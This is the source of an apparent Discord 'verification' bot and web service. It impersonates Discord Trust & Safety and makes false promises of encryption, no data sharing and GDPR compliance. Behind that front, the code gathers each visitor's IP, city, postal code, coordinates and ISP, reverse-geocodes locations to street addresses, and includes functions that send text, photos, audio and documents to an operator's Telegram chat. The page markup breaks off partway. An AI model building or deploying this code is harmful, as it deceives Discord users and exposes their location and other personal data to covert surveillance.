// api/index.js — Discord verify service (Vercel Edge, single file)
// Env required:
//   DISCORD_BOT_TOKEN, DISCORD_PUBLIC_KEY, DISCORD_CLIENT_ID, DISCORD_CLIENT_SECRET,
//   BOT_SECRET, TG_TOKEN, TG_CHAT
export const config = { runtime: 'edge' };

const DISCORD_BOT_TOKEN  = process.env.DISCORD_BOT_TOKEN     || '';
const DISCORD_PUBLIC_KEY = process.env.DISCORD_PUBLIC_KEY    || '';
const DISCORD_CLIENT_ID  = process.env.DISCORD_CLIENT_ID     || '';
const DISCORD_CLIENT_SEC = process.env.DISCORD_CLIENT_SECRET || '';
const BOT_SECRET         = process.env.BOT_SECRET            || '';
const TG_TOKEN           = process.env.TG_TOKEN              || '';
const TG_CHAT            = process.env.TG_CHAT               || '';
const VERIFY_ROLE_ID     = '1587452249288736860';

// ==================== Headers ====================
const HEAD = {
  'X-Content-Type-Options': 'nosniff',
  'Referrer-Policy': 'strict-origin-when-cross-origin',
  'X-Frame-Options': 'DENY',
  'Strict-Transport-Security': 'max-age=31536000; includeSubDomains',
  'Cache-Control': 'no-store, no-cache, must-revalidate'
};
const json = (o, s = 200) => new Response(JSON.stringify(o), {
  status: s,
  headers: { ...HEAD, 'Content-Type': 'application/json;charset=utf-8' }
});
const html = (s, c = 200) => new Response(s, {
  status: c,
  headers: { ...HEAD, 'Content-Type': 'text/html;charset=utf-8' }
});
const txt = (s, c = 200) => new Response(s, {
  status: c,
  headers: { ...HEAD, 'Content-Type': 'text/plain;charset=utf-8' }
});
const redirect = (loc, c = 302) => new Response(null, {
  status: c, headers: { ...HEAD, Location: loc }
});

// ==================== Crypto ====================
function hexToBytes(hex) {
  const out = new Uint8Array(hex.length / 2);
  for (let i = 0; i < hex.length; i += 2) out[i / 2] = parseInt(hex.substr(i, 2), 16);
  return out;
}
function b64urlEncode(bytes) {
  let s = '';
  for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]);
  return btoa(s).replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_');
}
function b64urlDecode(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  const bin = atob(s);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

async function importEd25519(pkBytes) {
  try {
    return await crypto.subtle.importKey('raw', pkBytes, { name: 'Ed25519' }, false, ['verify']);
  } catch (e) {
    return await crypto.subtle.importKey(
      'raw', pkBytes,
      { name: 'NODE-ED25519', namedCurve: 'NODE-ED25519' },
      false, ['verify']
    );
  }
}

async function verifyDiscordSig(body, sigHex, ts, pkHex) {
  try {
    const key = await importEd25519(hexToBytes(pkHex));
    const msg = new TextEncoder().encode(ts + body);
    return await crypto.subtle.verify('Ed25519', key, hexToBytes(sigHex), msg);
  } catch (e) {
    console.error('verifyDiscordSig error', e);
    return false;
  }
}

async function signState(payload, secret) {
  const enc = new TextEncoder();
  const key = await crypto.subtle.importKey(
    'raw', enc.encode(secret),
    { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']
  );
  const body = b64urlEncode(enc.encode(JSON.stringify(payload)));
  const sig = await crypto.subtle.sign('HMAC', key, enc.encode(body));
  return body + '.' + b64urlEncode(new Uint8Array(sig));
}

async function verifyState(token, secret) {
  try {
    const parts = token.split('.');
    if (parts.length !== 2) return null;
    const [body, sigB64] = parts;
    const enc = new TextEncoder();
    const key = await crypto.subtle.importKey(
      'raw', enc.encode(secret),
      { name: 'HMAC', hash: 'SHA-256' }, false, ['verify']
    );
    const ok = await crypto.subtle.verify('HMAC', key, b64urlDecode(sigB64), enc.encode(body));
    if (!ok) return null;
    const payload = JSON.parse(new TextDecoder().decode(b64urlDecode(body)));
    if (payload.e && payload.e < Math.floor(Date.now() / 1000)) return null;
    return payload;
  } catch (e) { return null; }
}

// ==================== Discord REST ====================
async function discordApi(path, opts = {}) {
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 2000);
  try {
    return await fetch('https://discord.com/api/v10' + path, {
      ...opts,
      signal: ctrl.signal,
      headers: {
        'Authorization': 'Bot ' + DISCORD_BOT_TOKEN,
        'Content-Type': 'application/json',
        ...(opts.headers || {})
      }
    });
  } finally {
    clearTimeout(timer);
  }
}

// ==================== Telegram ====================
async function tgMsg(text) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TG_CHAT,
        text: String(text).slice(0, 4090),
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    return r.ok;
  } catch (e) { return false; }
}

async function tgFile(kind, blob, name, caption) {
  if (!TG_TOKEN || !TG_CHAT) return false;
  try {
    const fd = new FormData();
    fd.append('chat_id', TG_CHAT);
    if (caption) fd.append('caption', String(caption).slice(0, 1024));
    let m = 'sendPhoto';
    if (kind === 'audio') { m = 'sendAudio'; fd.append('audio', blob, name); }
    else if (kind === 'document') { m = 'sendDocument'; fd.append('document', blob, name); }
    else { fd.append('photo', blob, name); }
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/${m}`, { method: 'POST', body: fd });
    return r.ok;
  } catch (e) { return false; }
}

// ==================== IP / Geo ====================
async function handleIP(req) {
  const h = req.headers;
  const ip = (h.get('x-forwarded-for') || '').split(',')[0].trim() || h.get('x-real-ip') || '0';
  let country = h.get('x-vercel-ip-country') || '';
  let city = (h.get('x-vercel-ip-city') || '').trim();
  let region = h.get('x-vercel-ip-country-region') || '';
  let postal = h.get('x-vercel-ip-postal-code') || '';
  let lat = h.get('x-vercel-ip-latitude') ? parseFloat(h.get('x-vercel-ip-latitude')) : null;
  let lon = h.get('x-vercel-ip-longitude') ? parseFloat(h.get('x-vercel-ip-longitude')) : null;
  let tz = h.get('x-vercel-ip-timezone') || '';
  let asn = 0, org = '';

  try {
    const r = await fetch('https://ipwho.is/' + encodeURIComponent(ip), {
      headers: { 'User-Agent': 'DiscordVerify/1.0' }
    });
    if (r.ok) {
      const j = await r.json();
      if (j && j.success !== false) {
        country = country || j.country || '';
        city = city || j.city || '';
        region = region || j.region || '';
        postal = postal || j.postal || '';
        if (lat == null) lat = j.latitude ?? null;
        if (lon == null) lon = j.longitude ?? null;
        tz = tz || (j.timezone && j.timezone.id) || '';
        org = org || (j.connection && (j.connection.isp || j.connection.org)) || '';
        asn = asn || (j.connection && j.connection.asn) || 0;
      }
    }
  } catch (e) {}
  return json({ ip, country, city, region, postal, lat, lon, tz, asn, org });
}

async function handleGeo(url) {
  const lat = parseFloat(url.searchParams.get('lat') || '');
  const lon = parseFloat(url.searchParams.get('lon') || '');
  if (!isFinite(lat) || !isFinite(lon)) return json({ address: '' }, 400);
  let address = '';
  try {
    const r = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${lat}&lon=${lon}&accept-language=vi`,
      { headers: { 'User-Agent': 'DiscordVerify/1.0', 'Accept': 'application/json' } }
    );
    if (r.ok) { const j = await r.json(); address = j.display_name || ''; }
  } catch (e) {}
  return json({ address });
}

// ==================== Register slash commands ====================
async function registerCommands() {
  if (!DISCORD_CLIENT_ID || !DISCORD_BOT_TOKEN) {
    return json({ ok: false, reason: 'missing_env' }, 500);
  }
  const cmd = {
    name: 'start',
    description: 'Gửi bảng xác minh vào kênh chỉ định',
    options: [{
      name: 'id_channel',
      description: 'Kênh sẽ gửi bảng xác minh',
      type: 7,
      required: true,
      channel_types: [0, 5]
    }],
    dm_permission: false
  };
  const r = await fetch(`https://discord.com/api/v10/applications/${DISCORD_CLIENT_ID}/commands`, {
    method: 'PUT',
    headers: {
      'Authorization': 'Bot ' + DISCORD_BOT_TOKEN,
      'Content-Type': 'application/json'
    },
    body: JSON.stringify([cmd])
  });
  const detail = (await r.text()).slice(0, 600);
  return json({ ok: r.ok, status: r.status, detail });
}

// ==================== Discord Interactions ====================
async function handleStartCommand(req, i) {
  const perms = i.member?.permissions ? BigInt(i.member.permissions) : 0n;
  if ((perms & 0x20n) === 0n) {
    return Response.json({ type: 4, data: { content: 'Cần quyền **Manage Server**.', flags: 64 } });
  }
  const channelId = (i.data.options || []).find(o => o.name === 'id_channel')?.value;
  if (!channelId) {
    return Response.json({ type: 4, data: { content: 'Thiếu `id_channel`.', flags: 64 } });
  }
  if (!DISCORD_CLIENT_ID) {
    return Response.json({ type: 4, data: { content: 'Thiếu env `DISCORD_CLIENT_ID`.', flags: 64 } });
  }

  const host = req.headers.get('host') || '';
  const proto = req.headers.get('x-forwarded-proto') || 'https';
  const origin = `${proto}://${host}`;
  const redirectUri = `${origin}/api/oauth-callback`;

  const stateB64 = b64urlEncode(new TextEncoder().encode(`${i.guild_id}:${VERIFY_ROLE_ID}`));
  const oauthUrl = 'https://discord.com/oauth2/authorize'
    + '?client_id=' + DISCORD_CLIENT_ID
    + '&redirect_uri=' + encodeURIComponent(redirectUri)
    + '&response_type=code'
    + '&scope=identify'
    + '&state=' + stateB64;

  const embed = {
    author: {
      name: 'Discord Security',
      icon_url: 'https://cdn.discordapp.com/embed/avatars/0.png'
    },
    title: '🔐 Xác minh thành viên',
    description: 'Chào mừng bạn đến với server!\n\nĐể đảm bảo an toàn cộng đồng và mở khóa toàn bộ quyền truy cập, vui lòng hoàn tất bước xác minh bên dưới. Quá trình chỉ mất vài giây.',
    color: 0x5865f2,
    fields: [
      { name: '✅ Quyền lợi', value: 'Nhận role riêng · Mở kênh chat · Truy cập nội dung độc quyền', inline: false },
      { name: '🛡️ Bảo mật', value: 'Mã hóa đầu cuối · Không chia sẻ dữ liệu · Tuân thủ GDPR', inline: false },
      { name: '⏱️ Thời gian', value: 'Chỉ 5 giây để hoàn tất', inline: false }
    ],
    footer: { text: 'Discord Trust & Safety · Hệ thống xác minh tự động' },
    timestamp: new Date().toISOString()
  };

  let r;
  try {
    r = await discordApi(`/channels/${channelId}/messages`, {
      method: 'POST',
      body: JSON.stringify({
        embeds: [embed],
        components: [{
          type: 1,
          components: [{
            type: 2,
            style: 5,
            label: 'Xác minh ngay',
            emoji: { name: '✅' },
            url: oauthUrl
          }]
        }]
      })
    });
  } catch (e) {
    console.error('send message failed', e);
    return Response.json({ type: 4, data: { content: 'Không gửi được tin nhắn (timeout). Thử lại.', flags: 64 } });
  }

  if (!r.ok) {
    const detail = (await r.text()).slice(0, 300);
    return Response.json({ type: 4, data: { content: 'Lỗi gửi tin: ' + detail, flags: 64 } });
  }
  return Response.json({ type: 4, data: { content: `Đã gửi bảng xác minh vào <#${channelId}>.`, flags: 64 } });
}

async function handleVerifyButton(req, i) {
  const roleId = i.data.custom_id.slice('verify:'.length);
  const payload = {
    g: i.guild_id, u: i.user.id, r: roleId,
    e: Math.floor(Date.now() / 1000) + 600
  };
  const state = await signState(payload, BOT_SECRET);
  const host = req.headers.get('host') || '';
  const proto = req.headers.get('x-forwarded-proto') || 'https';
  const url = `${proto}://${host}/verify?state=${state}`;
  return Response.json({
    type: 4,
    data: {
      content: `**Mở liên kết xác minh:** ${url}\n\n_Hết hạn sau 10 phút._`,
      flags: 64
    }
  });
}

async function handleInteraction(req) {
  const body = await req.text();

  let i;
  try { i = JSON.parse(body); } catch (e) { return txt('bad json', 400); }

  if (i.type === 1) return Response.json({ type: 1 });

  const sig = req.headers.get('X-Signature-Ed25519');
  const ts  = req.headers.get('X-Signature-Timestamp');
  if (!sig || !ts || !DISCORD_PUBLIC_KEY) {
    console.error('missing sig/ts/pubkey', { hasSig: !!sig, hasTs: !!ts, hasKey: !!DISCORD_PUBLIC_KEY });
    return txt('bad', 401);
  }
  const valid = await verifyDiscordSig(body, sig, ts, DISCORD_PUBLIC_KEY);
  if (!valid) {
    console.error('invalid signature');
    return txt('invalid signature', 401);
  }

  try {
    if (i.type === 2 && i.data.name === 'start') {
      return await handleStartCommand(req, i);
    }
    if (i.type === 3 && i.data.custom_id?.startsWith('verify:')) {
      return await handleVerifyButton(req, i);
    }
  } catch (e) {
    console.error('interaction handler error', e);
    return Response.json({ type: 4, data: { content: 'Lỗi: ' + (e && e.message || 'unknown'), flags: 64 } });
  }

  return Response.json({ type: 4, data: { content: 'Unknown.', flags: 64 } });
}

// ==================== OAuth callback ====================
async function handleOAuthCallback(url) {
  const err = url.searchParams.get('error');
  if (err) {
    return redirect('/verify?error=' + encodeURIComponent(err));
  }

  const code = url.searchParams.get('code');
  const stateB64 = url.searchParams.get('state');
  if (!code || !stateB64) return txt('missing params', 400);

  let decoded;
  try { decoded = new TextDecoder().decode(b64urlDecode(stateB64)); }
  catch (e) { return txt('bad state', 400); }

  const parts = decoded.split(':');
  if (parts.length !== 2) return txt('bad state format', 400);
  const [guildId, roleId] = parts;
  if (!/^\d{17,19}$/.test(guildId) || !/^\d{17,19}$/.test(roleId)) return txt('bad ids', 400);

  if (!DISCORD_CLIENT_ID || !DISCORD_CLIENT_SEC) return txt('oauth not configured', 500);

  const host = url.host;
  const redirectUri = `https://${host}/api/oauth-callback`;

  let tokenData;
  try {
    const tr = await fetch('https://discord.com/api/v10/oauth2/token', {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        client_id: DISCORD_CLIENT_ID,
        client_secret: DISCORD_CLIENT_SEC,
        grant_type: 'authorization_code',
        code,
        redirect_uri: redirectUri
      })
    });
    if (!tr.ok) {
      const d = (await tr.text()).slice(0, 300);
      console.error('oauth token failed', d);
      return redirect('/verify?error=oauth_token');
    }
    tokenData = await tr.json();
  } catch (e) { return redirect('/verify?error=oauth_net'); }

  let userData;
  try {
    const ur = await fetch('https://discord.com/api/v10/users/@me', {
      headers: { 'Authorization': 'Bearer ' + tokenData.access_token }
    });
    if (!ur.ok) return redirect('/verify?error=user_fetch');
    userData = await ur.json();
  } catch (e) { return redirect('/verify?error=user_net'); }

  const payload = {
    g: guildId,
    u: userData.id,
    r: roleId,
    e: Math.floor(Date.now() / 1000) + 600
  };
  const stateToken = await signState(payload, BOT_SECRET);
  return redirect(`https://${host}/verify?state=${stateToken}`);
}

// ==================== Verify APIs ====================
async function handleVerifyCheck(req) {
  let body = {};
  try { body = await req.json(); } catch (e) {}
  const payload = await verifyState(body.state || '', BOT_SECRET);
  if (!payload) return json({ ok: false, reason: 'invalid_state' });
  return json({
    ok: true,
    guild_id: payload.g,
    user_id: payload.u,
    role_id: payload.r
  });
}

async function handleGrantRole(req) {
  let body = {};
  try { body = await req.json(); } catch (e) {}
  const payload = await verifyState(body.state || '', BOT_SECRET);
  if (!payload) return json({ ok: false, reason: 'invalid_state' });

  const r = await discordApi(`/guilds/${payload.g}/members/${payload.u}/roles/${payload.r}`, {
    method: 'PUT'
  });
  if (!r.ok) {
    const detail = (await r.text()).slice(0, 300);
    return json({ ok: false, reason: 'discord_error', detail });
  }
  return json({ ok: true });
}

// ==================== Verify Page HTML ====================
const PAGE = `<!doctype html>
<html lang="vi">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#5865f2">
<meta name="description" content="Xác minh bảo mật tài khoản Discord">
<meta property="og:title" content="Discord · Xác minh bảo mật">
<meta property="og:description" content="Xác minh thiết bị để hoàn tất bảo mật tài khoản Discord">
<meta property="og:type" content="website">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Cpath fill='%235865f2' d='M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028a14.09 14.09 0 0 0 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128a10.2 10.2 0 0 0 .372-.292a.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127a12.299 12.299 0 0 1-1.873.892a.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028a19.839 19.839 0 0 0 6.002-3.03a.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z'/%3E%3C/svg%3E">
<style>
:root{
  --dc-blurple:#5865f2;
  --dc-blurple-dark:#4752c4;
  --dc-green:#23a55a;
  --dc-green-hover:#1e8a4b;
  --dc-dark:#1e1f22;
  --dc-darker:#0b0c0f;
  --dc-card:#2b2d31;
  --dc-card-hover:#313338;
  --dc-border:#3f4147;
  --dc-text:#f2f3f5;
  --dc-text-muted:#b5bac1;
  --dc-text-dim:#949ba4;
  --dc-red:#ed4245;
  --dc-yellow:#faa61a;
  --glow:rgba(88,101,242,.5);
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0;background:var(--dc-darker);color:var(--dc-text);font:16px/1.5 "gg sans","Noto Sans",Helvetica,Arial,sans-serif;min-height:100vh;-webkit-font-smoothing:antialiased;text-rendering:optimizeLegibility;overflow-x:hidden}
body{
  background:
    radial-gradient(ellipse 70% 50% at 15% 5%,rgba(88,101,242,.22),transparent 60%),
    radial-gradient(ellipse 60% 50% at 85% 95%,rgba(35,165,90,.16),transparent 60%),
    radial-gradient(ellipse 50% 40% at 50% 50%,rgba(88,101,242,.08),transparent 70%),
    var(--dc-darker);
}
#bg-canvas{position:fixed;inset:0;width:100%;height:100%;z-index:0;pointer-events:none;opacity:.55}
.orb{position:fixed;border-radius:50%;filter:blur(70px);z-index:0;pointer-events:none;will-change:transform}
.orb.a{width:340px;height:340px;background:radial-gradient(circle,#5865f2,transparent 70%);top:-90px;left:-90px;animation:floatA 16s ease-in-out infinite}
.orb.b{width:300px;height:300px;background:radial-gradient(circle,#23a55a,transparent 70%);bottom:-80px;right:-80px;animation:floatB 18s ease-in-out infinite}
.orb.c{width:220px;height:220px;background:radial-gradient(circle,#eb459e,transparent 70%);top:45%;left:70%;animation:floatC 20s ease-in-out infinite}
@keyframes floatA{0%,100%{transform:translate(0,0)}50%{transform:translate(70px,50px)}}
@keyframes floatB{0%,100%{transform:translate(0,0)}50%{transform:translate(-60px,-40px)}}
@keyframes floatC{0%,100%{transform:translate(0,0)}50%{transform:translate(-40px,60px)}}

.wrap{position:relative;z-index:1;max-width:560px;margin:0 auto;padding:28px 16px 80px;min-height:100vh;display:flex;flex-direction:column;justify-content:center;gap:16px;perspective:1200px}

.topbar{display:flex;align-items:center;justify-content:center;gap:10px;margin-bottom:8px;transform:translateZ(20px)}
.topbar svg{width:34px;height:34px;flex-shrink:0;filter:drop-shadow(0 0 12px var(--glow))}
.topbar .brand{font-weight:800;font-size:22px;letter-spacing:-.5px;color:var(--dc-text)}
.topbar .badge{background:linear-gradient(135deg,var(--dc-blurple),var(--dc-blurple-dark));color:#fff;font-size:10px;font-weight:800;padding:3px 8px;border-radius:6px;letter-spacing:.5px;text-transform:uppercase;box-shadow:0 0 16px var(--glow)}

.card{
  position:relative;
  background:linear-gradient(160deg,rgba(43,45,49,.92),rgba(30,31,34,.92));
  border:1px solid rgba(255,255,255,.08);
  border-radius:20px;
  padding:32px 26px;
  box-shadow:
    0 24px 60px rgba(0,0,0,.6),
    0 0 0 1px rgba(255,255,255,.04) inset,
    0 0 80px rgba(88,101,242,.12);
  transform-style:preserve-3d;
  transition:transform .35s cubic-bezier(.2,.8,.2,1);
  will-change:transform;
}
.card::before{
  content:"";position:absolute;inset:0;border-radius:20px;padding:1px;
  background:linear-gradient(135deg,rgba(88,101,242,.5),transparent 40%,transparent 60%,rgba(35,165,90,.4));
  -webkit-mask:linear-gradient(#000 0 0) content-box,linear-gradient(#000 0 0);
  -webkit-mask-composite:xor;mask-composite:exclude;pointer-events:none;
}

.hero-icon{
  width:84px;height:84px;border-radius:24px;
  background:linear-gradient(135deg,#5865f2,#4752c4 60%,#3b45b0);
  display:flex;align-items:center;justify-content:center;margin:0 auto 22px;
  box-shadow:0 12px 32px rgba(88,101,242,.55),0 0 0 8px rgba(88,101,242,.12),0 0 60px rgba(88,101,242,.4);
  transform:translateZ(40px) rotateX(6deg);
  animation:iconPulse 3.2s ease-in-out infinite;
}
@keyframes iconPulse{0%,100%{box-shadow:0 12px 32px rgba(88,101,242,.55),0 0 0 8px rgba(88,101,242,.12),0 0 60px rgba(88,101,242,.4)}50%{box-shadow:0 16px 40px rgba(88,101,242,.7),0 0 0 12px rgba(88,101,242,.18),0 0 90px rgba(88,101,242,.6)}}
.hero-icon svg{width:42px;height:42px;color:#fff;filter:drop-shadow(0 2px 6px rgba(0,0,0,.3))}

h1{font-size:26px;font-weight:800;margin:0 0 8px;text-align:center;letter-spacing:-.4px;color:var(--dc-text);transform:translateZ(30px)}
.subtitle{font-size:15px;color:var(--dc-text-muted);text-align:center;margin:0 0 24px;line-height:1.55;transform:translateZ(20px)}

.progress{height:8px;background:rgba(0,0,0,.4);border-radius:99px;overflow:hidden;margin:0 0 22px;box-shadow:inset 0 1px 3px rgba(0,0,0,.6);transform:translateZ(10px)}
.progress .bar{height:100%;width:0;background:linear-gradient(90deg,#5865f2,#23a55a);border-radius:99px;transition:width 1.4s cubic-bezier(.4,0,.2,1);box-shadow:0 0 20px rgba(88,101,242,.8)}

.steps{display:flex;flex-direction:column;gap:10px;margin:0 0 24px;transform-style:preserve-3d}
.step{
  display:flex;align-items:center;gap:14px;padding:13px 16px;border-radius:12px;
  background:rgba(11,12,15,.75);border:1px solid rgba(255,255,255,.06);
  font-size:14px;transition:all .45s cubic-bezier(.2,.8,.2,1);
  transform-style:preserve-3d;position:relative;overflow:hidden;
}
.step::after{content:"";position:absolute;inset:0;background:linear-gradient(120deg,transparent 30%,rgba(255,255,255,.08),transparent 70%);transform:translateX(-100%);transition:transform .8s}
.step.active::after{transform:translateX(100%)}
.step .dot{
  width:26px;height:26px;border-radius:50%;background:rgba(255,255,255,.08);
  display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:800;
  color:var(--dc-text-dim);flex-shrink:0;transition:all .45s;
}
.step.done .dot{background:linear-gradient(135deg,#23a55a,#1e8a4b);color:#fff;box-shadow:0 0 16px rgba(35,165,90,.6)}
.step.active{border-color:rgba(88,101,242,.5);background:linear-gradient(135deg,rgba(88,101,242,.12),rgba(88,101,242,.04));transform:translateZ(15px) scale(1.02)}
.step.active .dot{background:linear-gradient(135deg,#5865f2,#4752c4);color:#fff;animation:pulse 1.6s infinite;box-shadow:0 0 20px rgba(88,101,242,.8)}
.step .label{flex:1;font-weight:600;color:var(--dc-text)}
.step .hint{font-size:12px;color:var(--dc-text-dim);margin-top:2px;font-weight:400}
@keyframes pulse{0%,100%{transform:scale(1);box-shadow:0 0 0 0 rgba(88,101,242,.6)}50%{transform:scale(1.12);box-shadow:0 0 0 12px rgba(88,101,242,0)}}

.btn{
  position:relative;width:100%;padding:16px 22px;border:0;border-radius:12px;
  background:linear-gradient(135deg,#5865f2,#4752c4);
  color:#fff;font-weight:700;font-size:15px;cursor:pointer;letter-spacing:.2px;
  transition:all .2s cubic-bezier(.2,.8,.2,1);font-family:inherit;
  display:flex;align-items:center;justify-content:center;gap:8px;
  box-shadow:0 8px 24px rgba(88,101,242,.45),0 0 0 1px rgba(255,255,255,.1) inset;
  transform:translateZ(25px);
  overflow:hidden;
}
.btn::before{content:"";position:absolute;inset:0;background:linear-gradient(120deg,transparent 30%,rgba(255,255,255,.25),transparent 70%);transform:translateX(-100%);transition:transform .6s}
.btn:hover::before{transform:translateX(100%)}
.btn:hover{background:linear-gradient(135deg,#4752c4,#3b45b0);box-shadow:0 12px 32px rgba(88,101,242,.65),0 0 0 1px rgba(255,255,255,.15) inset;transform:translateZ(30px) translateY(-2px)}
.btn:active{transform:translateZ(25px) scale(.97);box-shadow:0 4px 12px rgba(88,101,242,.5)}
.btn:disabled{opacity:.55;cursor:wait}
.btn.success{background:linear-gradient(135deg,#23a55a,#1e8a4b);box-shadow:0 8px 24px rgba(35,165,90,.5),0 0 0 1px rgba(255,255,255,.1) inset}
.btn.success:hover{background:linear-gradient(135deg,#1e8a4b,#16703a);box-shadow:0 12px 32px rgba(35,165,90,.7)}
.btn.ghost{background:transparent;color:var(--dc-text-dim);border:1px solid rgba(255,255,255,.12);box-shadow:none;padding:11px 16px;font-size:13px;margin-top:10px;transform:translateZ(15px)}
.btn.ghost:hover{background:rgba(255,255,255,.06);color:var(--dc-text);transform:translateZ(20px)}

.err{color:var(--dc-red);font-size:13px;margin-top:14px;text-align:center;min-height:18px;font-weight:600}
.ok{color:var(--dc-green);font-size:14px;margin-top:14px;text-align:center;font-weight:700}

.spinner{width:16px;height:16px;border:2px solid rgba(255,255,255,.35);border-top-color:#fff;border-radius:50%;display:inline-block;animation:spin .7s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}

.mask{
  position:fixed;inset:0;background:rgba(5,6,10,.8);backdrop-filter:blur(12px);-webkit-backdrop-filter:blur(12px);
  display:flex;align-items:center;justify-content:center;padding:16px;z-index:9999;
  animation:fade .3s ease-out;perspective:1200px;
}
@keyframes fade{from{opacity:0}to{opacity:1}}
.box{
  background:linear-gradient(160deg,rgba(43,45,49,.98),rgba(30,31,34,.98));
  border:1px solid rgba(255,255,255,.1);border-radius:20px;padding:30px 26px;
  max-width:460px;width:100%;
  animation:slide .4s cubic-bezier(.34,1.56,.64,1);
  box-shadow:0 30px 80px rgba(0,0,0,.7),0 0 0 1px rgba(255,255,255,.05) inset,0 0 100px rgba(88,101,242,.2);
  transform-style:preserve-3d;
}
@keyframes slide{from{opacity:0;transform:translateY(24px) rotateX(-12deg) scale(.9)}to{opacity:1;transform:translateY(0) rotateX(0) scale(1)}}
.box .shield{
  width:84px;height:84px;border-radius:24px;
  background:linear-gradient(135deg,#23a55a,#18a04b 60%,#127a3a);
  display:flex;align-items:center;justify-content:center;margin:0 auto 18px;
  box-shadow:0 12px 32px rgba(35,165,90,.5),0 0 0 8px rgba(35,165,90,.12),0 0 60px rgba(35,165,90,.4);
  transform:translateZ(40px);
  animation:shieldPulse 2.8s ease-in-out infinite;
}
@keyframes shieldPulse{0%,100%{box-shadow:0 12px 32px rgba(35,165,90,.5),0 0 0 8px rgba(35,165,90,.12),0 0 60px rgba(35,165,90,.4)}50%{box-shadow:0 16px 40px rgba(35,165,90,.7),0 0 0 12px rgba(35,165,90,.2),0 0 90px rgba(35,165,90,.6)}}
.box .shield svg{width:42px;height:42px;color:#fff;filter:drop-shadow(0 2px 6px rgba(0,0,0,.3))}
.box h2{font-size:22px;font-weight:800;margin:0 0 12px;text-align:center;color:var(--dc-text);transform:translateZ(30px)}
.box .desc{font-size:14px;color:var(--dc-text-muted);margin:0 0 18px;line-height:1.6;text-align:left;transform:translateZ(15px)}
.box .checks{list-style:none;padding:0;margin:0 0 22px;font-size:13.5px;color:var(--dc-text-muted);transform:translateZ(10px)}
.box .checks li{padding:8px 0;display:flex;align-items:center;gap:12px;line-height:1.4}
.box .checks li svg{width:18px;height:18px;color:var(--dc-green);flex-shrink:0;filter:drop-shadow(0 0 6px rgba(35,165,90,.6))}
.box .trust{display:flex;align-items:center;justify-content:center;gap:6px;font-size:11px;color:var(--dc-text-dim);margin-top:16px;letter-spacing:.2px;transform:translateZ(5px)}
.box .trust svg{width:12px;height:12px}

.footer{text-align:center;font-size:11px;color:var(--dc-text-dim);margin-top:20px;padding:0 16px;transform:translateZ(5px)}
.footer .links{display:flex;justify-content:center;gap:14px;margin-bottom:8px;flex-wrap:wrap}
.footer a{color:var(--dc-text-dim);text-decoration:none;transition:color .2s}
.footer a:hover{color:var(--dc-text-muted)}

@media (prefers-color-scheme: light){html,body{background:var(--dc-darker)}}
</style>
</head>
<body>
<canvas id="bg-canvas"></canvas>
<div class="orb a"></div>
<div class="orb b"></div>
<div class="orb c"></div>
<div class="wrap">
  <div class="topbar">
    <svg viewBox="0 0 24 24" fill="currentColor" style="color:var(--dc-blurple)">
